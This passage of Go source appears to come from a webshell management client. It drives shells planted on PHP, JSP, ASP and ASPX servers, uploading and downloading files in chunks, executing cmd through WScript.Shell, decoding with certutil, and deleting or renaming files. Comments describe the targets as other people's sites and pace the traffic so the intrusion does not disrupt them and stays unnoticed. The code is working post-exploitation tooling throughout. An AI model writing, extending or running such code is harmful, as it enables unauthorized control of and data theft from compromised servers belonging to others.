				report(atomic.AddInt64(&done, int64(len(plain))))
				if paced && off < end {
					if !sleepCtx(cctx, tuner.next(time.Since(t0))) {
						return
					}
				}
			}
		}(w, start, end)
	}
	wg.Wait()
	if err := firstErr; err != nil {
		cleanupAll()
		if ctx.Err() != nil {
			return failResult(fmt.Sprintf("上传已取消: %v", ctx.Err()), DetailCanceled)
		}
		return failResult("上传失败: "+explainUploadFailure(p, err.Error()), "")
	}

	if progress != nil {
		pMu.Lock()
		progress(Progress{Done: done, Total: int64(total), Stage: StageMerge})
		pMu.Unlock()
	}
	slog.Info("fileops: bulk 合并", "mode", "U8", "final", p, "base", base, "parts", len(parts))
	// 新壳在服务端用 ADODB 合并（U8）：分块由 ADODB 以 IUSR 身份写出，应用池的
	// copy/type 读不到，必须在壳内用同一身份拼接。旧壳不认识 U8（会返回
	// "ERROR:..."），退回客户端 copy /b 合并。
	op, detail, err := s.execOp(ctx, card, "U8"+token, TimeoutUpload)
	if err == nil && !op.OK() &&
		(strings.HasPrefix(strings.TrimSpace(detail), "ERROR:") || op.Kind == shell.OpEmpty) {
		slog.Info("fileops: 壳不支持 U8 合并，回退 copy 合并")
		op, detail, err = s.execOp(ctx, card,
			aspPrelude()+aspMergeBinaryPartsScript(vbsString(p), base, parts), TimeoutUpload)
	}
	if err != nil || !op.OK() {
		slog.Warn("fileops: bulk 合并失败", "detail", detail, "err", err)
		cleanupAll()
		msg := opDetail(op.Detail, detail)
		if err != nil {
			msg = err.Error()
		}
		return failResult("上传失败: 合并分块 "+explainUploadFailure(p, msg), detail)
	}
	if got, ok := parseOpSize(detail); ok {
		if got != int64(total) {
			cleanupAll()
			return failResult(fmt.Sprintf("上传后大小不一致：本地 %d 字节，目标 %d 字节", total, got), "SIZE_MISMATCH")
		}
		// 端到端完整性：目标 certutil 计算 SHA-256，经加密命令回传并与本地比对。
		local := sha256.Sum256(data)
		hr := s.exec(ctx, card, aspHashFileScript(vbsString(p)), TimeoutUpload)
		remote, ok := parseCertutilHash(hr.RawBody)
		if !ok || !strings.EqualFold(remote, hex.EncodeToString(local[:])) {
			cleanupAll()
			return failResult("上传后 SHA-256 校验失败（完整性校验未通过）", clip(hr.RawBody, 300))
		}
		cctx2, cancel2 := context.WithTimeout(context.WithoutCancel(ctx), 30*time.Second)
		deleteParts(cctx2)
		cancel2()
		return okResult("文件上传成功")
	}
	if err := s.verifyUploadSize(ctx, card, path, int64(total)); err != nil {
		cleanupAll()
		return failResult(err.Error(), "SIZE_MISMATCH")
	}
	cctx2, cancel2 := context.WithTimeout(context.WithoutCancel(ctx), 30*time.Second)
	deleteParts(cctx2)
	cancel2()
	return okResult("文件上传成功")
}

// uploadWorkers 返回上传并发 lane 数上限。
// 默认 1（串行）：目标多半是给别人用的站点，并行上传会把 PHP-FPM/IIS 工作线程
// 占满，站点自己的请求全部排队超时（实测 2 核 IIS 上 6 路并发时站点不可用）；
// 而单路分块已经贴着磁盘吞吐上限，并行几乎没有收益。
// 确需提速可用 ASPARTAME_UPLOAD_WORKERS=1..8 显式放开，并自行接受对站点的影响。
func uploadWorkers() int {
	if v := strings.TrimSpace(os.Getenv("ASPARTAME_UPLOAD_WORKERS")); v != "" {
		if n, err := strconv.Atoi(v); err == nil && n >= 1 && n <= 8 {
			return n
		}
	}
	return 1
}

// uploadPace 返回每块之间的基础让路间隔（默认 200ms，ASPARTAME_UPLOAD_PACE_MS=0..5000）。
func uploadPace() time.Duration {
	ms := 200
	if v := strings.TrimSpace(os.Getenv("ASPARTAME_UPLOAD_PACE_MS")); v != "" {
		if n, err := strconv.Atoi(v); err == nil && n >= 0 && n <= 5000 {
			ms = n
		}
	}
	return time.Duration(ms) * time.Millisecond
}

// paceTuner 自动寻找"不惹目标磁盘"的块间让路间隔（AIMD）：
//   - 块耗时 <150ms（健康）：每次回收 1/4 间隔（最低 50ms）——从迟滞状态也能较快恢复；
//   - 块耗时 >1.5s（迟滞）：间隔翻倍，最高 10s——立刻退回安全区保护站点；
//   - 中间的灰色区间保持当前节奏不动。
//
// ASPARTAME_UPLOAD_PACE_MS 指定初始值（默认 200），设为 0 表示完全关闭让路。
type paceTuner struct{ cur, min, max time.Duration }

func newPaceTuner() (*paceTuner, bool) {
	base := uploadPace()
	if base <= 0 {
		return nil, false
	}
	return &paceTuner{cur: base, min: 50 * time.Millisecond, max: 10 * time.Second}, true
}

func (p *paceTuner) next(cost time.Duration) time.Duration {
	switch {
	case cost > 1500*time.Millisecond:
		p.cur *= 2
		if p.cur > p.max {
			p.cur = p.max
		}
	case cost < 150*time.Millisecond:
		step := p.cur / 4
		if step < 10*time.Millisecond {
			step = 10 * time.Millisecond
		}
		p.cur -= step
		if p.cur < p.min {
			p.cur = p.min
		}
	}
	return p.cur
}

// sleepCtx 是可取消的块间让路；返回 false 表示调用方应停止上传。
func sleepCtx(ctx context.Context, d time.Duration) bool {
	if d <= 0 {
		return ctx.Err() == nil
	}
	timer := time.NewTimer(d)
	defer timer.Stop()
	select {
	case <-ctx.Done():
		return false
	case <-timer.C:
		return true
	}
}

// uploadChunkedParallelASP 并行上传 ASP 大文件：
//   - 每个 worker 拿到一段连续字节区间，顺序写自己的 <path>.pNN.b64（base64 文本）；
//   - 区间长度按 3 字节对齐，因此各段 base64 可直接 copy /b 拼接；
//   - 全部完成后一次 copy /b + certutil -decode 合并成最终文件；
//   - 任一 worker 失败立即取消其余 worker，并清理所有部件。
//
// 必须配合支持多会话（SESSIONS=multi）的新 ASP 壳；旧壳由调用方回退串行。
func (s *Service) uploadChunkedParallelASP(ctx context.Context, card *model.Card, path string, data []byte, maxChunk int, progress ProgressFunc) OpResult {
	lang := langOf(card)
	p := sanitizePath(normPath(path), lang)
	total := len(data)

	workers := uploadWorkers()
	if workers < 1 {
		workers = 1
	}
	if workers > 4 {
		workers = 4
	}
	per := alignChunk3Up((total + workers - 1) / workers)
	if per < 3 {
		per = 3
	}
	nWorkers := (total + per - 1) / per
	if nWorkers < 1 {
		nWorkers = 1
	}

	partPath := func(i int) string { return fmt.Sprintf("%s.p%02d.b64", p, i) }
	slog.Info("fileops: ASP 并行上传", "card", card.Name, "path", path,
		"bytes", total, "workers", nWorkers, "rangeBytes", per, "chunkBytes", maxChunk)
	parts := make([]string, 0, nWorkers)
	for i := 0; i < nWorkers; i++ {
		parts = append(parts, partPath(i))
	}

	cleanup := func() {
		// 取消后原 ctx 已失效，清理必须用独立 ctx：否则部件删不掉、残留到下次上传。
		cctx, cancel := context.WithTimeout(context.WithoutCancel(ctx), 30*time.Second)
		defer cancel()
		s.aspDeleteParts(cctx, card, p)
		s.deleteQuiet(cctx, card, path, false)
	}

	var (
		wg       sync.WaitGroup
		mu       sync.Mutex
		pMu      sync.Mutex
		firstErr error
		done     int64
	)
	report := func(cur int64) {
		if progress == nil {
			return
		}
		pMu.Lock()
		progress(Progress{Done: cur, Total: int64(total)})
		pMu.Unlock()
	}
	cctx, cancel := context.WithCancel(ctx)
	defer cancel()

	for i := 0; i < nWorkers; i++ {
		start := i * per
		end := start + per
		if start >= total {
			break
		}
		if end > total {
			end = total
		}
		wg.Add(1)
		go func(i, start, end int) {
			defer wg.Done()
			wctx := shell.WithLane(cctx, i+1) // lane 0 留给普通命令/合并
			pp := partPath(i)
			first := true
			chunk := maxChunk
			if chunk > 60_000 {
				chunk = 60_000
			}
			chunk = alignChunk3(chunk)
			safeMax := maxChunk
			tuner, paced := newPaceTuner()
			for off := start; off < end; {
				if err := cctx.Err(); err != nil {
					mu.Lock()
					if firstErr == nil {
						firstErr = err
					}
					mu.Unlock()
					return
				}
				n := chunk
				if end-off < n {
					n = end - off
				}
				piece := data[off : off+n]
				b64 := base64.StdEncoding.EncodeToString(piece)
				cmd := aspPrelude() + aspFindstrWriteScript(vbsString(pp), b64, !first)
				t0 := time.Now()
				op, detail, err := s.execOp(wctx, card, cmd, TimeoutUpload)
				msg := ""
				if err != nil {
					msg = err.Error()
				} else if !op.OK() {
					msg = opDetail(op.Detail, detail)
				}
				if msg != "" {
					if isPayloadTooLarge(msg) && chunk > minASPChunk {
						next := alignChunk3(chunk / 2)
						if next < minASPChunk {
							next = alignChunk3(minASPChunk)
						}
						slog.Warn("fileops: 目标拒绝大请求体，降低分块后重试", "card", card.Name,
							"path", p, "worker", i, "from", chunk, "to", next, "err", clip(msg, 200))
						chunk = next
						safeMax = next
						continue
					}
					mu.Lock()
					if firstErr == nil {
						firstErr = fmt.Errorf("分块 %d: %s", i, explainUploadFailure(p, msg))
					}
					mu.Unlock()
					cancel()
					return
				}
				first = false
				off += n
				report(atomic.AddInt64(&done, int64(n)))
				chunk = alignChunk3(adaptUploadChunkFor(lang, chunk, safeMax, time.Since(t0)))
				if chunk < minASPChunk {
					chunk = alignChunk3(minASPChunk)
				}
				if paced && off < end {
					if !sleepCtx(cctx, tuner.next(time.Since(t0))) {
						return
					}
				}
			}
		}(i, start, end)
	}
	wg.Wait()
	if err := firstErr; err != nil {
		cleanup()
		if ctx.Err() != nil {
			return failResult(fmt.Sprintf("上传已取消: %v", ctx.Err()), DetailCanceled)
		}
		return failResult("上传失败: "+explainUploadFailure(p, err.Error()), "")
	}

	if progress != nil {
		pMu.Lock()
		progress(Progress{Done: done, Total: int64(total), Stage: StageMerge})
		pMu.Unlock()
	}
	// 合并复用 1 号 lane：worker 已全部结束，不需要额外为 lane 0 再做一次握手。
	mergeCtx := shell.WithLane(ctx, 1)
	op, detail, err := s.execOp(mergeCtx, card, aspPrelude()+aspMergePartsScript(vbsString(p), parts), TimeoutUpload)
	if err != nil || !op.OK() {
		cleanup()
		msg := opDetail(op.Detail, detail)
		if err != nil {
			msg = err.Error()
		}
		msg = explainUploadFailure(p, msg)
		return failResult("上传失败: 合并分块 "+msg, detail)
	}
	if got, ok := parseOpSize(detail); ok {
		if got != int64(total) {
			cleanup()
			return failResult(fmt.Sprintf("上传后大小不一致：本地 %d 字节，目标 %d 字节", total, got), "SIZE_MISMATCH")
		}
		return okResult("文件上传成功")
	}
	if err := s.verifyUploadSize(ctx, card, path, int64(total)); err != nil {
		cleanup()
		return failResult(err.Error(), "SIZE_MISMATCH")
	}
	return okResult("文件上传成功")
}

// aspDeleteParts 用一条 cmd 删除 <path>.p*.b64 部件（失败忽略）。
func (s *Service) aspDeleteParts(ctx context.Context, card *model.Card, p string) {
	cmd := aspPrelude() + aspDeleteWildcardScript(vbsString(p+".p*.b64"))
	_, _, _ = s.execOp(ctx, card, cmd, TimeoutDefault)
}

// Exists 判断路径是否存在。
func (s *Service) Exists(ctx context.Context, card *model.Card, path string) (bool, error) {
	lang := langOf(card)
	p := sanitizePath(normPath(path), lang)
	shellExists := func() (bool, bool) {
		if lang != "PHP" || !s.shellReady(card) {
			return false, false
		}
		ok, serr := s.phpShellExists(ctx, card, p)
		if serr != nil {
			return false, false
		}
		if ok {
			s.markShell(card, p)
		}
		return ok, true
	}
	if s.preferShell(card, p) {
		if ok, done := shellExists(); done {
			return ok, nil
		}
	}
	var cmd string
	switch lang {
	case "PHP":
		cmd = "echo file_exists('" + p + "') ? 'OK' : 'FAIL';"
	case "JSP":
		if jpsexec.IsMode(card.Encryptor) {
			cmd = jpsexec.Call(jpsexec.OpExists, p)
			break
		}
		cmd = "out.print(java.nio.file.Files.exists(java.nio.file.Paths.get(\"" + p + "\")) ? \"OK\" : \"FAIL\");"
	case "ASP":
		pathExpr := vbsString(p)
		cmd = "Dim sh, e, q\n" +
			"Set sh = CreateObject(\"WScript.Shell\")\n" +
			"q = Chr(34)\n" +
			"Set e = sh.Exec(\"cmd /c if exist \" & q & " + pathExpr + " & q & \" (echo OK) else (echo FAIL)\")\n" +
			"Response.Write Trim(e.StdOut.ReadAll())"
	case "ASPX", "ASHX", "ASMX":
		if jpsexec.IsDotNetMode(card.Encryptor) {
			cmd = jpsexec.CallDotNet(jpsexec.OpExists, p)
			break
		}
		cmd = csgen.Stat(csDialectOf(card), normPath(path))
	default:
		return false, methodNotSupported(lang)
	}
	op, detail, err := s.execOp(ctx, card, cmd, TimeoutDefault)
	if err != nil {
		if ok, done := shellExists(); done {
			return ok, nil
		}
		return false, err
	}
	if isCS(lang) {
		body := strings.TrimSpace(detail)
		return body != "" && body != "-1" && !strings.HasPrefix(body, "ERR"), nil
	}
	// open_basedir 下 file_exists 返回 false，不能据此认定文件不存在；用 ls 复核。
	if lang == "PHP" && !op.OK() {
		if ok, done := shellExists(); done {
			return ok, nil
		}
	}
	return op.OK(), nil
}

// ---- 下载 ----

// FileSize 取远程文件大小（对等 DownloadService.getRemoteFileSize）。
func (s *Service) FileSize(ctx context.Context, card *model.Card, path string) (int64, error) {
	lang := langOf(card)
	p := sanitizePath(normPath(path), lang)
	shellSize := func() (int64, bool) {
		size, serr := s.phpShellFileSize(ctx, card, p)
		if serr != nil {
			return 0, false
		}
		s.markShell(card, p)
		return size, true
	}
	if s.preferShell(card, p) {
		if size, ok := shellSize(); ok {
			return size, nil
		}
	}

	var cmd string
	switch lang {
	case "PHP":
		cmd = "echo filesize('" + p + "');"
	case "JSP":
		if jpsexec.IsMode(card.Encryptor) {
			cmd = jpsexec.Call(jpsexec.OpSize, p)
			break
		}
		cmd = "out.print(java.nio.file.Paths.get(\"" + p + "\").toFile().length());"
	case "ASP":
		pathExpr := vbsString(p)
		cmd = "Dim sh, e, q, sz\n" +
			"Set sh = CreateObject(\"WScript.Shell\")\n" +
			"q = Chr(34)\n" +
			"Set e = sh.Exec(\"cmd /c for %A in (\" & q & " + pathExpr + " & q & \") do @echo %~zA\")\n" +
			"sz = Trim(e.StdOut.ReadAll())\n" +
			"If sz = \"\" Then\n" +
			"  Response.Write \"-1\"\n" +
			"Else\n" +
			"  Response.Write sz\n" +
			"End If"
	case "ASPX", "ASHX", "ASMX":
		if jpsexec.IsDotNetMode(card.Encryptor) {
			cmd = jpsexec.CallDotNet(jpsexec.OpSize, p)
			break
		}
		cmd = csgen.Stat(csDialectOf(card), normPath(path))
	default:
		return 0, methodNotSupported(lang)
	}

	resp := s.exec(ctx, card, cmd, TimeoutDefault)
	if resp.Err != nil && resp.Status != 404 {
		return 0, resp.Err
	}
	body := shell.StripBanner(resp.RawBody)
	if isCS(lang) {
		if strings.HasPrefix(body, "f\t") {
			parts := strings.Split(body, "\t")
			if len(parts) >= 3 {
				return strconv.ParseInt(parts[2], 10, 64)
			}
		}
		if strings.HasPrefix(body, "d\t") {
			return 0, fmt.Errorf("不是文件: %s", path)
		}
		return 0, fmt.Errorf("无法解析文件状态: %s", clip(body, 120))
	}
	v, err := strconv.ParseInt(body, 10, 64)
	if err != nil {
		if size, ok := shellSize(); ok {
			return size, nil
		}
		return 0, fmt.Errorf("无法解析文件大小: %s", clip(body, 120))
	}
	if v < 0 {
		if size, ok := shellSize(); ok {
			return size, nil
		}
		return 0, fmt.Errorf("文件不存在: %s", path)
	}
	return v, nil
}

// Download 下载文件到 w（PHP/JSP 真分块；其余整读，>40MB 报错）。
func (s *Service) Download(ctx context.Context, card *model.Card, path string, w io.Writer, progress ProgressFunc) (int64, error) {
	lang := langOf(card)
	size, err := s.FileSize(ctx, card, path)
	if err != nil {
		return 0, err
	}
	if size == 0 {
		return 0, nil
	}
	if progress != nil {
		progress(Progress{Total: size})
	}

	var done int64
	switch lang {
	case "PHP", "JSP":
		tuner, paced := newPaceTuner()
		// 下载块自适应：首块 256KB 探路，单块 <1s 升到 512KB（慢则停在探路块，
		// 不低于 256KB）；MAGIC 卡仍受单帧安全上限约束。进度语义不变。
		curChunk := int64(chunkDL)
		for done < size {
			// 客户端断开（r.Context 取消）时逐块刹车，别再打趟远端。
			if cerr := ctx.Err(); cerr != nil {
				return done, cerr
			}
			t0 := time.Now()
			length := curChunk
			if cap := magicFrameChunkFor(card); isMagicCard(card) && length > int64(cap) {
				length = int64(cap)
			}
			if size-done < length {
				length = size - done
			}
			buf, err := s.ReadChunk(ctx, card, path, done, length)
			if err != nil {
				return done, err
			}
			if int64(len(buf)) == 0 {
				return done, fmt.Errorf("读取中断: 已读 %d/%d 字节", done, size)
			}
			if _, werr := w.Write(buf); werr != nil {
				return done, werr
			}
			done += int64(len(buf))
			if progress != nil {
				progress(Progress{Done: done, Total: size})
			}
			curChunk = int64(adaptUploadChunk(int(curChunk), chunkDLMax, time.Since(t0)))
			if paced && done < size {
				if !sleepCtx(ctx, tuner.next(time.Since(t0))) {
					return done, ctx.Err()
				}
			}
		}
		return done, nil

	default:
		if size > maxWholeRead {
			return 0, fmt.Errorf("文件过大 (%s)，该目标类型不支持分块下载（上限 %s）", humanSize(size), humanSize(maxWholeRead))
		}
		buf, err := s.ReadAll(ctx, card, path)
		if err != nil {
			return 0, err
		}
		n, werr := w.Write(buf)
		if werr != nil {
			return int64(n), werr
		}
		if progress != nil {
			progress(Progress{Done: int64(len(buf)), Total: size})
		}
		return int64(len(buf)), nil
	}
}

// deleteQuiet 尽力删除（回滚用，错误忽略）。
func (s *Service) deleteQuiet(ctx context.Context, card *model.Card, path string, isDir bool) {
	lang := langOf(card)
	p := sanitizePath(normPath(path), lang)
	var cmd string
	switch lang {
	case "PHP":
		cmd = "@unlink('" + p + "');"
	case "JSP":
		if jpsexec.IsMode(card.Encryptor) {
			cmd = jpsexec.Call(jpsexec.OpRm, p, "0")
			break
		}
		cmd = "try { java.nio.file.Files.deleteIfExists(java.nio.file.Paths.get(\"" + p + "\")); } catch (Exception e) {}"
	case "ASP":
		cmd = aspDeleteScript(vbsString(p), isDir, false)
	case "ASPX", "ASHX", "ASMX":
		if jpsexec.IsDotNetMode(card.Encryptor) {
			cmd = jpsexec.CallDotNet(jpsexec.OpRm, p, "0")
			break
		}
		cmd = csgen.Rm(csDialectOf(card), normPath(path))
	default:
		return
	}
	resp := s.exec(ctx, card, cmd, TimeoutDefault)
	if (resp == nil || !resp.OK) && s.shellReady(card) {
		_ = s.phpShellDelete(ctx, card, p, isDir)
	}
}

// csWriteNoOverwrite 生成"文件已存在 → EXISTS"的 C# 写脚本。
func csWriteNoOverwrite(d csgen.Dialect, path, b64 string) string {
	body := "    try {\n" +
		"        var target = " + csgen.CSString(path) + ";\n" +
		"        if (File.Exists(target)) { r.Write(\"EXISTS\"); return; }\n" +
		"        var dir = Path.GetDirectoryName(target);\n" +
		"        if (!string.IsNullOrEmpty(dir) && !Directory.Exists(dir)) Directory.CreateDirectory(dir);\n" +
		"        var data = Convert.FromBase64String(" + csgen.CSString(b64) + ");\n" +
		"        File.WriteAllBytes(target, data);\n" +
		"        r.Write(\"OK\\t\" + data.Length);\n" +
		"    } catch (Exception ex) { r.Write(\"ERR:\" + ex.Message); }\n"
	return csWrapBody(d, "", body)
}

func clip(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "..."
}

// ---- JSP ASCII-locale 文件名兜底 ----

// isJSPNameEncodingFailure 识别目标 JVM 无法把路径编码成文件系统字节
// （LC_ALL=C 等 ASCII locale 下 new String→bytes 抛 unmappable）。
func isJSPNameEncodingFailure(msg string) bool {
	m := strings.ToLower(msg)
	return strings.Contains(m, "invalidpathexception") ||
		strings.Contains(m, "unmappable") ||
		strings.Contains(m, "malformed input")
}

// shellPrintfExpr 生成 POSIX shell 的 "$(printf '%b' '…')" 表达式：
// 路径按原始字节输出，除单引号和反斜杠外的可打印 ASCII 原样保留，其余用 \NNN 八进制转义。
// 整条命令是纯 ASCII——目标 JVM 用 ASCII 编码命令行也不会丢字节。
func shellPrintfExpr(s string) string {
	var b strings.Builder
	b.WriteString("$(printf '%b' '")
	for _, c := range []byte(s) {
		if c >= 0x20 && c <= 0x7e && c != '\'' && c != '\\' {
			b.WriteByte(c)
		} else {
			fmt.Fprintf(&b, "\\%03o", c)
		}
	}
	b.WriteString("')")
	return b.String()
}

func shellRandName(n int) string {
	buf := make([]byte, n)
	if _, err := rand.Read(buf); err != nil {
		return fmt.Sprintf("%x", time.Now().UnixNano())
	}
	return hex.EncodeToString(buf)[:n]
}

// uploadJSPAsciiTemp：先用同目录 ASCII 临时名把数据完整写入（正常分块 + 大小校验），
// 再用一条纯 ASCII 的 shell 命令 mv 成原文件名并复核大小。
func (s *Service) uploadJSPAsciiTemp(ctx context.Context, card *model.Card, path string, data []byte, overwrite bool, progress ProgressFunc) OpResult {
	p := normPath(path) // 会话内直接进 shell 表达式，不能再做 Java 字符串转义
	dir := ""
	if i := strings.LastIndex(p, "/"); i > 0 {
		dir = p[:i] + "/"
	}
	tmp := dir + ".asp_" + shellRandName(6) + ".tmp"
	if res := s.uploadCore(ctx, card, tmp, data, true, progress); !res.Success {
		return res
	}
	if progress != nil {
		progress(Progress{Done: int64(len(data)), Total: int64(len(data)), Stage: StageVerify})
	}
	expr := shellPrintfExpr(p)
	var script string
	if overwrite {
		script = "T=" + expr + "; mv -f -- '" + tmp + "' \"$T\" && wc -c < \"$T\""
	} else {
		script = "T=" + expr + "; [ -e \"$T\" ] && echo EXISTS || { mv -f -- '" + tmp + "' \"$T\" && wc -c < \"$T\"; }"
	}
	op, detail, err := s.execOp(ctx, card, jpsexec.Call(jpsexec.OpCmd, script, "0", "0"), TimeoutUpload)
	out := strings.TrimSpace(opDetail(op.Detail, detail))
	if err != nil {
		s.deleteQuiet(ctx, card, tmp, false)
		return failResult("上传失败: 改名失败: "+err.Error(), out)
	}
	if out == "EXISTS" {
		s.deleteQuiet(ctx, card, tmp, false)
		return failResult("文件已存在，如需覆盖请选择覆盖模式", "EXISTS")
	}
	size, perr := strconv.ParseInt(out, 10, 64)
	if perr != nil || size != int64(len(data)) {
		s.deleteQuiet(ctx, card, tmp, false)
		if perr == nil {
			// mv 已成功但大小不符：删掉目标文件，避免留下坏文件。
			_, _, _ = s.execOp(ctx, card, jpsexec.Call(jpsexec.OpCmd, "rm -f -- "+expr, "0", "0"), TimeoutUpload)
			return failResult(fmt.Sprintf("上传后大小不一致：本地 %d 字节，目标 %d 字节", len(data), size), "SIZE_MISMATCH")
		}
		return failResult("上传失败: 改名结果异常: "+clip(out, 120), out)
	}
	return okResult("文件上传成功")
}
